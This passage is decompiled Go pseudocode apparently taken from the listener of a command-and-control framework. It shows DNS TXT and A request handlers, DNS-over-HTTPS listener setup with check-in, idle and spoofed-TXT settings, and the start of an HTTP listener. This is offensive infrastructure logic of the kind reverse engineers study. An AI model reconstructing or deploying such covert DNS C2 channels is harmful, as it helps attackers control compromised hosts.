  `github.com/miekg/dns.TXT` *v40; // [rsp+3Ah] [rbp-28h]
  uint8 *v41; // [rsp+42h] [rbp-20h]
  __int128 v42; // [rsp+4Ah] [rbp-18h] BYREF
  __int64 v43; // [rsp+6Ah] [rbp+8h]
  __int64 v44; // [rsp+6Ah] [rbp+8h]
  __int64 v45; // [rsp+72h] [rbp+10h]
  __int64 v46; // [rsp+72h] [rbp+10h]
  _QWORD *v47; // [rsp+7Ah] [rbp+18h]
  _QWORD *v48; // [rsp+7Ah] [rbp+18h]
  _QWORD *v49; // [rsp+82h] [rbp+20h]
  _QWORD *v50; // [rsp+82h] [rbp+20h]
  void *v51; // [rsp+8Ah] [rbp+28h]
  void *v52; // [rsp+8Ah] [rbp+28h]
  __int64 v53; // [rsp+92h] [rbp+30h]
  __int64 v54; // [rsp+92h] [rbp+30h]
  __int64 v55; // [rsp+9Ah] [rbp+38h]
  __int64 v56; // [rsp+A2h] [rbp+40h]
  `struct { F uintptr; .autotmp_32 string }` *`p_struct { F uintptr; .autotmp_32 string }`; // 0:rax.8
  `github.com/miekg/dns.TXT` *`p_github.com/miekg/dns.TXT`; // 0:rax.8
  `[1]string` *`p_[1]string`; // 0:rax.8
  _2__QWORDs v60; // 0:kr50_16.16
  _2__QWORDs v61; // 0:kr70_16.16
  _3__QWORDs v62; // 0:kr00_24.24
  _3__QWORDs v63; // 0:kr28_24.24

  while ( (unsigned __int64)&v39 <= *(_QWORD *)(v8 + 16) )
  {
    v44 = a1;
    v46 = a2;
    v48 = a3;
    v50 = a4;
    v52 = a5;
    v54 = a6;
    v55 = a7;
    v56 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v44;
    a2 = v46;
    a3 = v48;
    a4 = v50;
    a5 = v52;
    a6 = v54;
    a7 = v55;
    a8 = v56;
  }
  v47 = a3;
  v49 = a4;
  v45 = a2;
  v43 = a1;
  v53 = a6;
  v51 = a5;
  v62 = strings.genSplit(a5, a6, a7, a8, 0, -1);
  if ( v62._1 == 0 )
    runtime.panicIndex(0, 0, 0);
  v10 = strings.TrimRight(1, v9, *(_QWORD *)v62._0, &unk_90F040);
  if ( v11 != 0 )
  {
    v36 = v11;
    v38 = v10;
    v63 = strings.genSplit(v10, v11, &unk_90F040, 1, 0, -1);
    if ( v63._1 == 2 )
    {
      v34 = *(_QWORD *)(v63._0 + 8LL);
      v37 = *(_QWORD *)v63._0;
      v12 = *(_QWORD *)(v63._0 + 24LL);
      v35 = v12;
      v13 = *(_QWORD *)(v63._0 + 16LL);
      v39 = v13;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
      {
        `sync.(*Mutex).lockSlow`(&stru_B89900);
        v13 = v39;
        v12 = v35;
      }
      v30 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59090, v13, v12)._1;
      v14 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
      if ( v14 != 0 )
      {
        v33 = v30;
        `sync.(*Mutex).unlockSlow`(&stru_B89900, v14);
        v30 = v33;
      }
      if ( v30 != 0 )
      {
        v60 = strconv.ParseInt(v37, v34, 16, 64);
        if ( v60._1 == 0 )
        {
          main.handle_existing_dnsTXT_requests(v43, v45, v47, v49, v51, v53, v39, v35, v60._0);
          return;
        }
      }
    }
    else if ( v63._1 == 1 )
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B89900);
      v31 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59090, v38, v36)._1;
      v15 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
      if ( v15 != 0 )
      {
        v32 = v31;
        `sync.(*Mutex).unlockSlow`(&stru_B89900, v15);
        v31 = v32;
      }
      if ( v31 != 0 )
      {
        main.handle_new_dnsTXT_requests(v43, v45, v47, v51, v53, v38, v36);
        return;
      }
    }
  }
  v42 = 0;
  v16 = runtime.convTstring(v51, v53);
  *(_QWORD *)&v42 = &RTYPE_string;
  *((_QWORD *)&v42 + 1) = v16;
  v61 = fmt.Sprintf("DNS-TXT: Suspicious or cached query-0: %s", 41, &v42, 1, 1);
  v41 = (uint8 *)v61._0;
  `p_struct { F uintptr; .autotmp_32 string }` = (`struct { F uintptr; .autotmp_32 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_32 string }`);
  `p_struct { F uintptr; .autotmp_32 string }`->.F = (uintptr)main.handle_dnsTXT_requests.func1;
  `p_struct { F uintptr; .autotmp_32 string }`->.autotmp_32.len = v61._1;
  if ( dword_B89DB0 != 0 )
  {
    v18 = runtime.gcWriteBarrier1();
    v17 = v41;
    *v18 = v41;
  }
  else
  {
    v17 = v41;
  }
  `p_struct { F uintptr; .autotmp_32 string }`->.autotmp_32.str = v17;
  runtime.newproc(`p_struct { F uintptr; .autotmp_32 string }`);
  `p_github.com/miekg/dns.TXT` = (`github.com/miekg/dns.TXT` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.TXT`);
  `p_github.com/miekg/dns.TXT`->Hdr.Name.len = v53;
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v51;
  v40 = `p_github.com/miekg/dns.TXT`;
  `p_github.com/miekg/dns.TXT`->Hdr.Name.str = (uint8 *)v51;
  `p_github.com/miekg/dns.TXT`->Hdr.Rrtype = 0x10u;
  `p_github.com/miekg/dns.TXT`->Hdr.Class = 1u;
  `p_github.com/miekg/dns.TXT`->Hdr.Ttl = 1;
  `p_[1]string` = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  v19 = (void *)v49[12];
  (*`p_[1]string`)[0].len = v49[13];
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v19;
  (*`p_[1]string`)[0].str = (uint8 *)v19;
  v20 = v40;
  v40->Txt.len = 1;
  v20->Txt.cap = 1;
  if ( dword_B89DB0 != 0 )
  {
    v21 = runtime.gcWriteBarrier2();
    *v21 = `p_[1]string`;
    v21[1] = v20->Txt.array;
  }
  v20->Txt.array = (string *)`p_[1]string`;
  v22 = v47;
  v23 = v47[9] + 1LL;
  v24 = v47[8];
  if ( v47[10] < v23 )
  {
    v24 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
    v47[10] = v26;
    if ( dword_B89DB0 != 0 )
    {
      v27 = runtime.gcWriteBarrier2();
      *v27 = (void *)v24;
      v27[1] = (void *)v47[8];
    }
    v47[8] = v24;
    v23 = v25;
    v22 = v47;
    v20 = v40;
  }
  v22[9] = v23;
  v28 = 16 * (v23 - 1);
  *(_QWORD *)(v24 + v28) = `go.itab.*dns.TXT,*dns.RR`;
  if ( dword_B89DB0 != 0 )
  {
    v29 = runtime.gcWriteBarrier2();
    *v29 = v20;
    v29[1] = *(void **)(v24 + v28 + 8);
  }
  *(_QWORD *)(v24 + v28 + 8) = v20;
  (*(void (__golang **)(__int64))(v43 + 80))(v45);
}


/* ---- main.handle_dnsTXT_requests.func1  @ ./brute_listener_api.go:2432  ---- */


/* ---- main.(*c2_arghandler).dns_request_handler  @ ./brute_listener_api.go:2440  ---- */
// main.(*c2_arghandler).dns_request_handler
void __golang `main.(*c2_arghandler).dns_request_handler`(
        `*main.c2_arghandler` a1,
        `github.com/miekg/dns.ResponseWriter` a2,
        `*github.com/miekg/dns.Msg` a3)
{
  __int64 v3; // r14
  signed __int64 Opcode; // rdx
  __int64 v5; // rax
  __int64 v6; // rbx
  `github.com/miekg/dns.Msg` *v7; // rdx
  void **v8; // r11
  `github.com/miekg/dns.Question` *array; // r9
  `github.com/miekg/dns.Question` *v10; // r10
  __int64 len; // r11
  uint16 Qtype; // r12
  uint16 Qclass; // r13
  uint8 *str; // r10
  void **v15; // r11
  __int64 v16; // rax
  __int64 v17; // rbx
  `github.com/miekg/dns.Question` *v18; // rdx
  signed __int64 v19; // rsi
  signed __int64 i; // rdi
  uint16 v21; // r8
  __int64 v22; // [rsp+0h] [rbp-58h]
  signed __int64 v23; // [rsp+8h] [rbp-50h]
  signed __int64 v24; // [rsp+10h] [rbp-48h]
  char v25[32]; // [rsp+18h] [rbp-40h] BYREF
  `github.com/miekg/dns.Msg` *v26; // [rsp+38h] [rbp-20h]
  __int64 v27; // [rsp+40h] [rbp-18h] BYREF
  `github.com/miekg/dns.Question` *v28; // [rsp+48h] [rbp-10h]
  `*main.c2_arghandler` v29; // [rsp+60h] [rbp+8h]
  main.c2_arghandler *v30; // [rsp+60h] [rbp+8h]
  `*github.com/miekg/dns.Msg` v31; // [rsp+78h] [rbp+20h]
  `github.com/miekg/dns.Msg` *v32; // [rsp+78h] [rbp+20h]
  `github.com/miekg/dns.Msg` *`p_github.com/miekg/dns.Msg`; // 0:rax.8
  `github.com/miekg/dns.ResponseWriter` v34; // 0:^A8.16
  `github.com/miekg/dns.ResponseWriter` v35; // 0:^A8.16
  _2__QWORDs v36; // 0:kr00_16.16
  _2__QWORDs v37; // 0:kr10_16.16
  _2__QWORDs v38; // 0:kr20_16.16

  while ( (unsigned __int64)&v27 <= *(_QWORD *)(v3 + 16) )
  {
    v30 = a1;
    v35 = a2;
    v32 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v30;
    a2 = v35;
    a3 = v32;
  }
  v31 = a3;
  v29 = a1;
  v34 = a2;
  `p_github.com/miekg/dns.Msg` = (`github.com/miekg/dns.Msg` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.Msg`);
  `p_github.com/miekg/dns.Msg`->MsgHdr.Id = v31->MsgHdr.Id;
  `p_github.com/miekg/dns.Msg`->MsgHdr.Response = true;
  Opcode = v31->MsgHdr.Opcode;
  `p_github.com/miekg/dns.Msg`->MsgHdr.Opcode = Opcode;
  if ( Opcode == 0 )
  {
    `p_github.com/miekg/dns.Msg`->MsgHdr.RecursionDesired = v31->MsgHdr.RecursionDesired;
    `p_github.com/miekg/dns.Msg`->MsgHdr.CheckingDisabled = v31->MsgHdr.CheckingDisabled;
  }
  v26 = `p_github.com/miekg/dns.Msg`;
  `p_github.com/miekg/dns.Msg`->MsgHdr.Rcode = 0;
  if ( v31->Question.len != 0 )
  {
    v5 = runtime.makeslice(&`RTYPE_github.com/miekg/dns.Question`, 1, 1);
    v7 = v26;
    v26->Question.len = 1;
    v7->Question.cap = 1;
    if ( dword_B89DB0 != 0 )
    {
      v8 = runtime.gcWriteBarrier2();
      *v8 = (void *)v5;
      v8[1] = v7->Question.array;
    }
    v7->Question.array = (`github.com/miekg/dns.Question` *)v5;
    if ( v31->Question.len == 0 )
      runtime.panicIndex(0, v6, 0);
    array = v7->Question.array;
    v10 = v31->Question.array;
    len = v10->Name.len;
    Qtype = v10->Qtype;
    Qclass = v10->Qclass;
    str = v10->Name.str;
    array->Name.len = len;
    array->Qtype = Qtype;
    array->Qclass = Qclass;
    if ( dword_B89DB0 != 0 )
    {
      v15 = runtime.gcWriteBarrier2();
      *v15 = str;
      v15[1] = array->Name.str;
    }
    array->Name.str = str;
    `p_github.com/miekg/dns.Msg` = v7;
  }
  `p_github.com/miekg/dns.Msg`->Compress = false;
  v36 = runtime.concatstring2(v25, v29->dnshost.str, v29->dnshost.len, &unk_90F040, 1);
  v16 = ((__int64 (__golang *)(_QWORD, _QWORD))strings.ToLower)(v36._0, v36._1);
  if ( v31->MsgHdr.Opcode == 0 )
  {
    v22 = v17;
    v27 = v16;
    v18 = v26->Question.array;
    v19 = v26->Question.len;
    v24 = v19;
    for ( i = 0; i < v19; ++i )
    {
      v23 = i;
      v28 = v18;
      v21 = v18->Qtype;
      if ( v21 == 1 )
      {
        v37 = strings.ToLower(v18->Name.str, v18->Name.len);
        main.handle_dnsA_requests((__int64)v34.tab, (__int64)v34.data, v26, v29, (void *)v37._0, v37._1, v27, v22);
        v18 = v28;
        v19 = v24;
        i = v23;
      }
      else if ( v21 == 16 )
      {
        v38 = strings.ToLower(v18->Name.str, v18->Name.len);
        main.handle_dnsTXT_requests((__int64)v34.tab, (__int64)v34.data, v26, v29, (void *)v38._0, v38._1, v27, v22);
        v18 = v28;
        v19 = v24;
        i = v23;
      }
      ++v18;
    }
  }
}


/* ---- main.run_dns_listener  @ ./brute_listener_api.go:2466  ---- */
// main.run_dns_listener
__int64 __golang main.run_dns_listener(void *a1, uint8 *a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  __int64 *v5; // rdx
  __int64 v6; // rax
  _QWORD *v7; // rax
  void **v8; // rdx
  _QWORD *v9; // rax
  uint8 **v10; // rdx
  _QWORD *v11; // rax
  __int64 *v12; // rdx
  _QWORD *v13; // rax
  void **v14; // rcx
  uint8 *v15; // r8
  void (__golang **v16)(); // r9
  void **v17; // r11
  _QWORD *v18; // rax
  uint8 **v19; // rdx
  __int64 v20; // rax
  __int64 i; // rcx
  main.c2_arghandler *v22; // rcx
  void **v23; // r11
  __int64 v24; // rdx
  _QWORD *v25; // rsi
  void *v26; // r8
  void **v27; // r11
  uint8 *v28; // r8
  void **v29; // r11
  uint8 *v30; // r10
  void **v31; // r11
  uint8 *v32; // r12
  void **v33; // r11
  void **v34; // r11
  main.c2_arghandler *v35; // rdx
  void **v36; // r11
  `github.com/miekg/dns.Server` *v37; // rcx
  void **v38; // r11
  uint8 *str; // rdx
  __int64 v40; // rax
  uint8 *v41; // rcx
  void **v42; // r11
  `github.com/miekg/dns.Server` *v43; // rcx
  void *v44; // rdx
  void **v45; // r11
  __int64 v46; // rax
  __int64 v47; // rbx
  void *data; // rbx
  char v50; // [rsp+1h] [rbp-101h] BYREF
  __int64 v51; // [rsp+2h] [rbp-100h]
  __int64 v52; // [rsp+Ah] [rbp-F8h]
  __int64 v53; // [rsp+12h] [rbp-F0h]
  __int64 v54; // [rsp+1Ah] [rbp-E8h]
  __int64 v55; // [rsp+22h] [rbp-E0h]
  __int64 v56; // [rsp+2Ah] [rbp-D8h]
  __int64 v57; // [rsp+32h] [rbp-D0h]
  __int64 v58; // [rsp+3Ah] [rbp-C8h]
  __int64 v59; // [rsp+42h] [rbp-C0h] BYREF
  __int64 v60; // [rsp+4Ah] [rbp-B8h]
  __int64 v61; // [rsp+52h] [rbp-B0h]
  char v62[32]; // [rsp+5Ah] [rbp-A8h] BYREF
  _QWORD *v63; // [rsp+7Ah] [rbp-88h]
  main.c2_arghandler *p_main.c2_arghandler; // [rsp+82h] [rbp-80h]
  void *v65; // [rsp+8Ah] [rbp-78h]
  __int64 v66; // [rsp+92h] [rbp-70h]
  __int64 v67; // [rsp+9Ah] [rbp-68h]
  __int64 v68; // [rsp+A2h] [rbp-60h]
  __int64 v69; // [rsp+AAh] [rbp-58h]
  __int64 v70; // [rsp+B2h] [rbp-50h]
  uint8 *v71; // [rsp+BAh] [rbp-48h]
  `github.com/miekg/dns.Server` *`p_github.com/miekg/dns.Server`; // [rsp+C2h] [rbp-40h]
  void *v73; // [rsp+CAh] [rbp-38h]
  uint8 *v74; // [rsp+D2h] [rbp-30h]
  void (__golang **v75)(); // [rsp+DAh] [rbp-28h]
  uint8 *v76; // [rsp+E2h] [rbp-20h]
  context.Context v77; // [rsp+EAh] [rbp-18h]
  void *v78; // [rsp+10Ah] [rbp+8h]
  void *v79; // [rsp+10Ah] [rbp+8h]
  uint8 *v80; // [rsp+112h] [rbp+10h]
  uint8 *v81; // [rsp+112h] [rbp+10h]
  __int64 v82; // [rsp+11Ah] [rbp+18h]
  __int64 v83; // [rsp+11Ah] [rbp+18h]
  $A188B6792918E23EA3BD8DA9F8C39160 *v84; // 0:rax.8
  $40093F27315F398F610BEC6400DBDA41 *v85; // 0:rax.8
  `struct { F uintptr; .autotmp_35 string }` *`p_struct { F uintptr; .autotmp_35 string }`; // 0:rax.8
  $F8EB30EA488C18DA35148CDE6400FB37 *v87; // 0:rax.8
  _2__QWORDs v88; // 0:kr20_16.16
  _2__QWORDs v89; // 0:kr30_16.16
  _2__QWORDs v90; // 0:kr40_16.16
  _2__QWORDs v91; // 0:kr50_16.16
  _2__QWORDs v92; // 0:kr60_16.16
  error v93; // 0:kr70_16.16
  _3__QWORDs v94; // 0:kr00_24.24
  _3__QWORDs v95; // 0:kr80_24.24
  context.Context v96; // 0:rbx.8,8:rcx.8

  while ( (unsigned __int64)&v59 <= *(_QWORD *)(v3 + 16) )
  {
    v79 = a1;
    v81 = a2;
    v83 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v79;
    a2 = v81;
    a3 = v83;
  }
  v77.data = nullptr;
  v80 = a2;
  v82 = a3;
  v78 = a1;
  v50 = 0;
  v4 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, a1, "host", 4);
  if ( (RTYPE *)*v4 != &RTYPE_string )
    runtime.panicdottypeE(*v4, &RTYPE_string, &`RTYPE_interface {}`);
  v5 = (__int64 *)v4[1];
  v70 = *v5;
  v57 = v5[1];
  v6 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v78, "dnshost-lntdll", 7);
  if ( *(RTYPE **)v6 != &RTYPE_string )
    runtime.panicdottypeE(*(_QWORD *)v6, &RTYPE_string, &`RTYPE_interface {}`);
  v94 = strings.genSplit(**(_QWORD **)(v6 + 8), *(_QWORD *)(*(_QWORD *)(v6 + 8) + 8LL), &unk_90EFE0, 1, 0, -1);
  v63 = (_QWORD *)v94._0;
  v51 = v94._1;
  v7 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v78, "checkinA", 8);
  if ( (RTYPE *)*v7 != &RTYPE_string )
    runtime.panicdottypeE(*v7, &RTYPE_string, &`RTYPE_interface {}`);
  v8 = (void **)v7[1];
  v74 = (uint8 *)*v8;
  v60 = (__int64)v8[1];
  v9 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v78, "idleA", 5);
  if ( (RTYPE *)*v9 != &RTYPE_string )
    runtime.panicdottypeE(*v9, &RTYPE_string, &`RTYPE_interface {}`);
  v10 = (uint8 **)v9[1];
  v71 = *v10;
  v58 = (__int64)v10[1];
  v11 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v78, "port", 4);
  if ( (RTYPE *)*v11 != &RTYPE_string )
    runtime.panicdottypeE(*v11, &RTYPE_string, &`RTYPE_interface {}`);
  v12 = (__int64 *)v11[1];
  v66 = *v12;
  v53 = v12[1];
  v13 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v78, "spoofTxt", 8);
  if ( (RTYPE *)*v13 != &RTYPE_string )
    runtime.panicdottypeE(*v13, &RTYPE_string, &`RTYPE_interface {}`);
  v14 = (void **)v13[1];
  v65 = *v14;
  v52 = (__int64)v14[1];
  v95 = context.WithCancel(`go.itab.*context.backgroundCtx,*context.Context`, &unk_B89820);
  v77.data = (void *)v95._2;
  v50 = 1;
  if ( v51 == 0 )
    runtime.panicIndex(0, v95._1, 0);
  v75 = (void (__golang **)())v95._2;
  v73 = (void *)v95._1;
  v77.tab = (void *)v95._0;
  v88 = runtime.concatstring2(0, "c0d817e3675adf34f1839e58e46ecb63.", 33, *v63, v63[1]);
  v68 = v88._0;
  v55 = v88._1;
  v84 = ($A188B6792918E23EA3BD8DA9F8C39160 *)runtime.newobject(&RTYPE_$A188B6792918E23EA3BD8DA9F8C39160);
  v84->.F = (uintptr)main.run_dns_listener.func1;
  v84->idleA.len = v58;
  if ( dword_B89DB0 != 0 )
  {
    v17 = runtime.gcWriteBarrier2();
    v15 = v71;
    *v17 = v71;
    v16 = v75;
    v17[1] = v75;
  }
  else
  {
    v15 = v71;
    v16 = v75;
  }
  v84->idleA.str = v15;
  v84->cancel = v16;
  `github.com/miekg/dns.(*ServeMux).Handle`(qword_B59438, v68, v55, `go.itab.*dns.HandlerFunc,*dns.Handler`, v84);
  v18 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v78, "host", 4);
  if ( (RTYPE *)*v18 != &RTYPE_string )
    runtime.panicdottypeE(*v18, &RTYPE_string, &`RTYPE_interface {}`);
  v19 = (uint8 **)v18[1];
  v76 = *v19;
  v61 = (__int64)v19[1];
  v20 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v78, "port", 4);
  if ( *(RTYPE **)v20 != &RTYPE_string )
    runtime.panicdottypeE(*(_QWORD *)v20, &RTYPE_string, &`RTYPE_interface {}`);
  v89 = runtime.concatstring3(
          v62,
          v76,
          v61,
          &unk_90EFD8,
          1,
          **(_QWORD **)(v20 + 8),
          *(_QWORD *)(*(_QWORD *)(v20 + 8) + 8LL));
  v69 = v89._0;
  v56 = v89._1;
  for ( i = 0; v51 > i; i = v61 )
  {
    v59 = i;
    p_main.c2_arghandler = (main.c2_arghandler *)runtime.newobject(&RTYPE_main.c2_arghandler);
    v90 = runtime.concatstring2(0, "doh://", 6, v69, v56);
    v22 = p_main.c2_arghandler;
    p_main.c2_arghandler->this_c2.len = v90._1;
    if ( dword_B89DB0 != 0 )
    {
      v23 = runtime.gcWriteBarrier2();
      *v23 = (void *)v90._0;
      v23[1] = v22->this_c2.str;
    }
    v22->this_c2.str = (uint8 *)v90._0;
    v24 = 2 * v59;
    v25 = v63;
    v26 = (void *)v63[2 * v59];
    v22->dnshost.len = v63[2 * v59 + 1];
    if ( dword_B89DB0 != 0 )
    {
      v27 = runtime.gcWriteBarrier2();
      *v27 = v26;
      v27[1] = v22->dnshost.str;
    }
    v22->dnshost.str = (uint8 *)v26;
    v22->this_c2_id.len = v82;
    if ( dword_B89DB0 != 0 )
    {
      v29 = runtime.gcWriteBarrier2();
      v28 = v80;
      *v29 = v80;
      v29[1] = v22->this_c2_id.str;
    }
    else
    {
      v28 = v80;
    }
    v22->this_c2_id.str = v28;
    v22->checkinA.len = v60;
    if ( dword_B89DB0 != 0 )
    {
      v31 = runtime.gcWriteBarrier2();
      v30 = v74;
      *v31 = v74;
      v31[1] = v22->checkinA.str;
    }
    else
    {
      v30 = v74;
    }
    v22->checkinA.str = v30;
    v22->idleA.len = v58;
    if ( dword_B89DB0 != 0 )
    {
      v33 = runtime.gcWriteBarrier2();
      v32 = v71;
      *v33 = v71;
      v33[1] = v22->idleA.str;
    }
    else
    {
      v32 = v71;
    }
    v22->idleA.str = v32;
    v22->spoofTxt.len = v52;
    if ( dword_B89DB0 != 0 )
    {
      v34 = runtime.gcWriteBarrier2();
      *v34 = v65;
      v34[1] = v22->spoofTxt.str;
    }
    v22->spoofTxt.str = (uint8 *)v65;
    v67 = v25[v24];
    v54 = v25[v24 + 1];
    v85 = ($40093F27315F398F610BEC6400DBDA41 *)runtime.newobject(&RTYPE_$40093F27315F398F610BEC6400DBDA41);
    v85->F = (uintptr)`main.(*c2_arghandler).dns_request_handler-fm`;
    if ( dword_B89DB0 != 0 )
    {
      v36 = runtime.gcWriteBarrier1();
      v35 = p_main.c2_arghandler;
      *v36 = p_main.c2_arghandler;
    }
    else
    {
      v35 = p_main.c2_arghandler;
    }
    v85->R = v35;
    v61 = v59 + 1;
    `github.com/miekg/dns.(*ServeMux).Handle`(qword_B59438, v67, v54, `go.itab.*dns.HandlerFunc,*dns.Handler`, v85);
  }
  `p_github.com/miekg/dns.Server` = (`github.com/miekg/dns.Server` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.Server`);
  v91 = runtime.concatstring3(0, v70, v57, &unk_90EFD8, 1, v66, v53);
  v37 = `p_github.com/miekg/dns.Server`;
  `p_github.com/miekg/dns.Server`->Addr.len = v91._1;
  if ( dword_B89DB0 != 0 )
  {
    v38 = runtime.gcWriteBarrier2();
    *v38 = (void *)v91._0;
    v38[1] = v37->Addr.str;
  }
  v37->Addr.str = (uint8 *)v91._0;
  v37->Net.len = 3;
  if ( dword_B89DB0 != 0 )
  {
    str = v37->Net.str;
    *runtime.gcWriteBarrier1() = str;
  }
  v37->Net.str = (uint8 *)&unk_84C14D;
  v40 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v78, "dnshost-lntdll", 7);
  if ( *(RTYPE **)v40 != &RTYPE_string )
    runtime.panicdottypeE(*(_QWORD *)v40, &RTYPE_string, &`RTYPE_interface {}`);
  v92 = runtime.concatstring2(
          0,
          "Starting listener doh://",
          24,
          **(_QWORD **)(v40 + 8),
          *(_QWORD *)(*(_QWORD *)(v40 + 8) + 8LL));
  v61 = v92._1;
  v76 = (uint8 *)v92._0;
  `p_struct { F uintptr; .autotmp_35 string }` = (`struct { F uintptr; .autotmp_35 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_35 string }`);
  `p_struct { F uintptr; .autotmp_35 string }`->.F = (uintptr)main.run_dns_listener.func3;
  `p_struct { F uintptr; .autotmp_35 string }`->.autotmp_35.len = v61;
  if ( dword_B89DB0 != 0 )
  {
    v42 = runtime.gcWriteBarrier1();
    v41 = v76;
    *v42 = v76;
  }
  else
  {
    v41 = v76;
  }
  `p_struct { F uintptr; .autotmp_35 string }`->.autotmp_35.str = v41;
  runtime.newproc(`p_struct { F uintptr; .autotmp_35 string }`);
  v87 = ($F8EB30EA488C18DA35148CDE6400FB37 *)runtime.newobject(&RTYPE_$F8EB30EA488C18DA35148CDE6400FB37);
  v87->.F = (uintptr)main.run_dns_listener.func2;
  if ( dword_B89DB0 != 0 )
  {
    v45 = runtime.gcWriteBarrier2();
    v43 = `p_github.com/miekg/dns.Server`;
    *v45 = `p_github.com/miekg/dns.Server`;
    v44 = v78;
    v45[1] = v78;
  }
  else
  {
    v43 = `p_github.com/miekg/dns.Server`;
    v44 = v78;
  }
  v87->dnsDOHServer = v43;
  v87->listener_config = v44;
  runtime.newproc(v87);
  v46 = (*((__int64 (__golang **)(void *))v77.tab + 4))(v73);
  runtime.chanrecv1(v46, &v50);
  v96.tab = v77.tab;
  v96.data = v73;
  v93 = `github.com/miekg/dns.(*Server).ShutdownContext`(`p_github.com/miekg/dns.Server`, v96);
  data = v93.data;
  if ( v93.tab != nullptr )
  {
    runtime.newproc(off_895768);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v80, v82);
    v47 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v47 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v47);
    runtime.newproc(off_8956D8);
  }
  v50 = 0;
  return (*(__int64 (__golang **)(_QWORD, void *))v77.data)(*(_QWORD *)v77.data, data);
}


/* ---- main.run_dns_listener.func1  @ ./brute_listener_api.go:2476  ---- */


/* ---- main.run_dns_listener.func1.1  @ ./brute_listener_api.go:2502  ---- */
// main.run_dns_listener.func1.1
__int64 __golang main.run_dns_listener.func1.1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"DNS listener shutdown initiated remotely", 40);
}


/* ---- main.run_dns_listener.func3  @ ./brute_listener_api.go:2522  ---- */


/* ---- main.run_dns_listener.func2  @ ./brute_listener_api.go:2523  ---- */


/* ---- main.run_dns_listener.func2.1  @ ./brute_listener_api.go:2527  ---- */


/* ---- main.run_dns_listener.func4  @ ./brute_listener_api.go:2535  ---- */
// main.run_dns_listener.func4
__int64 __golang main.run_dns_listener.func4(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"DNS listener killed", 19);
}


/* ---- main.run_http_listener  @ ./brute_listener_api.go:2546  ---- */
// main.run_http_listener
__int64 __golang main.run_http_listener(void *a1, uint8 *a2, __int64 a3, `github.com/gorilla/websocket.Conn` *a4)
{
  __int64 v4; // r14
  _QWORD *v5; // rax
  __int64 v6; // rdx
  __int64 v7; // rax
  uint8 *v8; // rcx
  void **v9; // r11
  `net/http.ServeMux` *v10; // rsi
  void **v11; // r11
  void (__golang **v12)(); // rdx
  void **v13; // r11
  _QWORD *v14; // rax
  __int64 v15; // rax
  _QWORD *v16; // rax
  __int64 v17; // rcx
  main.c2_arghandler *v18; // rcx
  void **v19; // r11
  uint8 *v20; // rbx
  void **v21; // r11
  uint8 *v22; // rsi
  void **v23; // r11
  main.c2_arghandler *v24; // rdx
  `net/http.ServeMux` **v25; // rax
  `net/http.ServeMux` *v26; // rdx
  void **v27; // r11
  __int64 v28; // rbx
  uint8 *v29; // rcx
  void **v30; // r11
  `net/http.Server` *v31; // rcx
  void **v32; // r11
  uint8 *v33; // rdx
  void **v34; // r11
  uint8 *v35; // rdx
  uint8 *v36; // rdx
  void **v37; // r11
  uint8 *v38; // rdx
  `github.com/gorilla/websocket.Conn` *v39; // rbx
  void *v40; // rsi
  void **v41; // r11
  __int64 v42; // rax
  uint8 *tab; // rcx
  void **v44; // r11
  __int64 v45; // rbx
  _QWORD *v46; // rax
  __int64 v47; // rcx
